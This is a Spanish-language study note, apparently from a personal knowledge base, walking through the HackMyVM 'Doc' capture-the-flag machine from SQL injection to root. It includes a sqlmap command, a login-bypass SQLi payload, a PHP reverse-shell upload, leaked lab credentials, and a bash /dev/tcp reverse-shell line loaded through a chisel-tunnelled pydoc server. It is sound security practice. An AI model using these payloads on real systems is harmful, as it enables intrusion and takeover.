---
tipo: fuente
autor: "HackMyVM"
url: "https://hackmyvm.eu/machines/machine.php?vm=Doc"
formato: máquina
leido: 
aliases:
  - HackMyVM Doc
  - Doc
tags:
  - dominio/web
  - plataforma/linux
---

# @hackmyvm-doc

## De qué va

Máquina **Doc** de HackMyVM (Linux, Fácil). Cadena **web → root**: **SQLi** en el login da el panel, un upload arbitrario da shell, una cred en código mueve lateral, y el root es un binario de sudo que lanza un **servidor pydoc** reenviado con `chisel`.

## Cadena en una línea

web (Traffic Offense Management) → `/admin/login.php` **SQLi** (`sqlmap`, boolean+time blind) → panel → **upload arbitrario** (avatar) → `www-data` → `initialize.php` filtra `bella:be114yTU` → `su bella` → `sudo /usr/bin/doc` lanza `pydoc3.9 -p 7890` → **chisel** reenvía 7890 → el servidor pydoc **carga/ejecuta módulos Python** → subo `.py` con reverse shell → `sudo doc` → `root`.

## Foothold — SQLi → upload

> **Técnica:** [[MOC - SQL injection]] · [[sqlmap]] · [[MOC - File upload]] · [[File upload bypass - matriz de referencia]]
>
> 1. `/admin/login.php` es **SQLi**. `sqlmap -r request.txt --level 3 --risk 3 --batch` → boolean-based + time-based en `username`. Bypass de login con `-2409' OR 9836=9836-- -`.
> 2. El panel sube el avatar con un **input mal configurado** → subo una reverse shell PHP.
> 3. **Confirma:** shell `www-data`; `initialize.php` en `~/html/traffic_offense` filtra `bella:be114yTU`.

^foothold

## Lateral — cred en código

> **Técnica:** [[Búsqueda de credenciales en Linux - matriz de referencia]] (config web)
>
> 1. `initialize.php` tiene `DB_USERNAME=bella` / `DB_PASSWORD=be114yTU`.
> 2. **Confirma:** `su -l bella`; `user.txt`.

^lateral

## Root — sudo pydoc server + chisel

> **Técnica:** [[Enumeración de privesc Linux - matriz de referencia]] (sudo) · [[Reenvío de puertos local y remoto]] · [[chisel - túnel reverso]] · [[pydoc -p - servidor que ejecuta módulos]]
>
> 1. `sudo -l` → `NOPASSWD: /usr/bin/doc`. `strings /usr/bin/doc` → corre `pydoc3.9 -p 7890` (servidor de doc en `localhost`).
> 2. El servidor pydoc sirve/ejecuta **módulos Python** del sistema. Reenvío el 7890 con `chisel client ... R:7890:127.0.0.1:7890`, creo un `.py` con `os.system("bash -i >& /dev/tcp/.../1234 0>&1")`, y lo invoco desde el navegador por el puerto reenviado.
> 3. **Confirma:** `sudo doc` corre el servidor como root → al cargar mi módulo, shell `root`; `root.txt`.

^root

## Qué me llevo

- [ ] Técnicas que alimenta este box → [[sqlmap]] · [[chisel - túnel reverso]] · [[pydoc -p - servidor que ejecuta módulos]] (`probado:` → fecha real **solo si lo corrí**, `contexto: hackmyvm-doc`)
- [ ] Candidato a zettel: **`pydoc -p` como RCE** — un `sudo` que lanza un servidor pydoc deja ejecutar módulos Python arbitrarios como root. Enlace naranja arriba.
- [ ] Candidato a fila de matriz: **servidor local privilegiado alcanzado por túnel reverso** (chisel `R:`) — comparte patrón con [[@htb-servmon]].

## Notas

Web de libro (SQLi→upload→cred en config). El root es poco común: `sudo /usr/bin/doc` arranca un **servidor pydoc** (`-p 7890`) que corre como root y **carga módulos Python**; si colocás un `.py` malicioso y lo pedís por el puerto (reenviado con chisel porque escucha en localhost), ejecuta como root.
